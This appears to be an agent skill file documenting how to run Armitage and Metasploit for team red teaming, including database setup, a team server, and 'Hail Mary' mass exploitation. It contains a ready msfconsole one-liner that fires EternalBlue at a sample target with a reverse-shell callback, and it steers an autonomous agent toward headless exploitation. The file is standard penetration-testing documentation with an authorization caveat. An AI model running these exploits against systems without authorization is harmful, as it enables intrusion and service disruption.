---
name: armitage
description: Use this skill whenever a task involves the Armitage graphical front-end for Metasploit, GUI-driven exploitation, team-based / collaborative red teaming over a shared Metasploit session, the "Hail Mary" automated exploitation feature, visualizing targets and sessions, a Metasploit team server, Cortana scripting, or any use of armitage. Trigger on phrases like "open Armitage", "launch the Metasploit GUI", "run Hail Mary", "set up a team server", "collaborative exploitation", "visualize the Metasploit sessions", or any mention of armitage directly — even if the user doesn't name it but the task is GUI/team-based Metasploit operation. Note: for autonomous, headless command-line work, prefer msfconsole / the Metasploit RPC API over this GUI.
---

# Armitage

## What It Is

Armitage is a Java GUI front-end for the Metasploit Framework, built for team-based red teaming: a shared visual map of hosts and sessions, point-and-click module launching, automated exploit suggestion, and the "Hail Mary" mass-exploitation feature. It drives Metasploit over the same RPC interface (`msfrpcd`) that other clients use.

**Check installed:** `which armitage` (and `msfconsole --version` for the Metasploit backend)
**No root strictly required** to run the GUI, but it needs: a **running PostgreSQL + Metasploit database** (`msfdb init`/`msfdb start`), the Metasploit RPC daemon, **Java**, and an **X11 display** (it is a graphical app — it will not run on a pure headless console without an X server / X-forwarding / virtual framebuffer). For an autonomous headless agent, `msfconsole` or the Metasploit RPC API is usually the better fit.

---

## How It Works

1. **Database** — Metasploit's PostgreSQL DB must be initialized and running (`msfdb init` once, then `msfdb start`).
2. **RPC server** — Armitage connects to a Metasploit RPC server (`msfrpcd`, default port `55553`). Launching Armitage locally can start one for you; team mode uses `teamserver`.
3. **Connect dialog** — on launch a GUI prompts for host, port, user, and password of the RPC server.
4. **Targets** — you add/scan hosts (Hosts → Nmap Scan / MSF scans); discovered hosts appear as icons on a graph.
5. **Exploitation** — "Attacks → Find Attacks" populates per-host attack menus; choose a module manually, or "Attacks → Hail Mary" to auto-launch all matching exploits.
6. **Sessions** — successful exploits yield Meterpreter/shell sessions shown in the GUI; multiple operators on a team server share the same sessions.

**Default behavior:** none scriptable from the shell — Armitage is interactive. The shell command `armitage` only opens the GUI/connect dialog. Automation inside Armitage is done with **Cortana** scripts, not command-line flags.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `armitage` (opens GUI; requires an X display). Background with `armitage &` only if a display is available.
- **This is a GUI tool.** It is **not** controllable via command-line flags. An autonomous/headless agent cannot meaningfully "run" Armitage without a graphical environment and human-style interaction. **Prefer `msfconsole -q -x "<commands>"` or the Metasploit RPC API for scripted exploitation.**
- **Prerequisites to start first:** `msfdb init` (once) → `msfdb start` → ensure RPC reachable. For collaboration: `teamserver <listen-ip> <shared-password>`.
- **Privileges:** GUI runs as a normal user; some scans/exploits and raw operations want root. PostgreSQL/msfdb setup may need sudo.
- **Timeouts:** the GUI runs indefinitely until closed. Hail Mary against many hosts can run for a long time and is extremely noisy.
- **Exit codes:** as a long-lived GUI process, exit code is not a useful success signal — operational results live in the Metasploit database/sessions.
- **Nothing-found vs failure:** no sessions after Hail Mary = no exploit landed (patched/hardened targets), not a tool failure. A failure is the GUI not connecting to RPC (DB/RPC not running, wrong creds/port).
- **Cleanup:** close the GUI; stop the team server; `msfdb stop` if you started it. Kill any stray `msfrpcd`/`java` processes Armitage spawned.
- **Chain output to:** the shared Metasploit session DB feeds the rest of the kit — pivot/loot via Meterpreter, hand sessions to other Metasploit modules, export hosts/services from the DB; pair with nmap (import scans), Cortana scripts (automation).

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Initialize the Metasploit DB (first time) | `msfdb init` |
| Start the database | `msfdb start` |
| Launch the Armitage GUI (needs X display) | `armitage` |
| Launch in background | `armitage &` |
| Start a collaborative team server | `teamserver <listen-ip> <password>` |
| Headless / scripted exploitation instead | `msfconsole -q -x "<commands>"` (use this for autonomous work) |
| Stop the database when done | `msfdb stop` |

---

## Connection Parameters (Connect dialog / RPC)

| Field | Typical value | Notes |
|-------|---------------|-------|
| Host | `127.0.0.1` | RPC server address (team-server IP for collaboration) |
| Port | `55553` | Default Metasploit RPC (`msfrpcd`) port |
| User | `msf` | RPC username |
| Pass | (your choice) | Set when starting the team server / RPC |

---

## Team Server (Collaborative Mode)

`teamserver` starts a Metasploit RPC server plus a deconfliction server so multiple operators run one shared Armitage instance.

```bash
# On the shared attack host (run as root; needs the public/reachable IP):
teamserver 10.10.14.5 SharedPassw0rd
# Operators then point their Armitage Connect dialog at:
#   Host 10.10.14.5  Port 55553  User msf  Pass SharedPassw0rd
```

- All connected operators see the same hosts, sessions, and loot in real time.
- The team server prints a cert fingerprint on start — operators verify it on connect.

---

## Workflow Inside the GUI

| Step | Menu / action |
|------|---------------|
| Add targets | Hosts → Add Hosts, or Hosts → Nmap Scan |
| Enumerate services | MSF scans populate services per host |
| Find applicable exploits | Attacks → Find Attacks |
| Manual exploit | Right-click host → Attack → choose module |
| Automated mass exploit | Attacks → **Hail Mary** (launches all matching exploits — very loud) |
| Post-exploitation | Right-click a session → Meterpreter / shell / pivot |
| Automate | Armitage → Scripts → load a **Cortana** script |

---

## Common Commands

```bash
# First-time setup: initialize and start the Metasploit database
msfdb init
msfdb start

# Launch the Armitage GUI (requires an X display / X-forwarding)
armitage &

# Collaborative engagement: start a team server, then connect Armitage clients to it
teamserver 10.10.14.5 SharedPassw0rd

# Headless alternative for autonomous work (recommended for Hannibal):
msfconsole -q -x "db_status; workspace; hosts; exit"
msfconsole -q -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS 10.0.0.5; set LHOST 10.10.14.5; run; exit"

# Tear down
msfdb stop
```

---

## Caveats

- **Authorization is mandatory.** Armitage launches real Metasploit exploits against live targets. Only use against systems you own or are explicitly authorized (in writing) to test.
- **GUI-only, not flag-driven.** Armitage has no useful command-line interface for automation — it opens a graphical app. A headless agent should drive Metasploit via `msfconsole`/RPC instead.
- **Needs a display.** Without an X server (or X-forwarding / Xvfb), `armitage` cannot run. This makes it a poor fit for fully autonomous, console-only operation.
- **Hail Mary is extremely noisy and risky.** It fires every applicable exploit at every host — it can crash services, trip every IDS/EDR, and is unsuitable for stealthy or production engagements.
- **Heavy prerequisites.** Requires PostgreSQL, the Metasploit database, the RPC server, and Java all working; connection failures are usually a missing/stopped DB or RPC, or wrong port/creds.
- **Maintenance status.** Armitage is not actively developed; for professional team operations consider Metasploit + msfconsole directly, or commercial/maintained C2 frameworks (Cobalt Strike, Sliver, Havoc).
- **Automation is via Cortana**, Armitage's own scripting language — not shell. Confirm availability and syntax in your build's Help/Scripts menu.
